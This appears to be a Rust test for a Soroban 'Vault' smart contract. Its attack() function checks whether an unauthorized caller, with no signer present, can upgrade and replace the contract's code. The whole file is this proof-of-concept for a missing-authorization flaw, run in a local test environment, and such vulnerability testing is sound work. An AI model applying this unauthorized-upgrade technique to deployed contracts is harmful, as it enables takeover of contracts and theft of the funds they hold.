// Anyone can replace the contract's code.

use super::*;
use crate::support::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let admin = Address::generate(&env);
    let code = upload_empty_contract(&env);
    env.mock_all_auths();
    VaultClient::new(&env, &env.register(Vault, (admin.clone(),))).upgrade(&code);

    let client = VaultClient::new(&env, &env.register(Vault, (admin,)));
    no_signer(&env);
    client.try_upgrade(&code).is_ok()
}
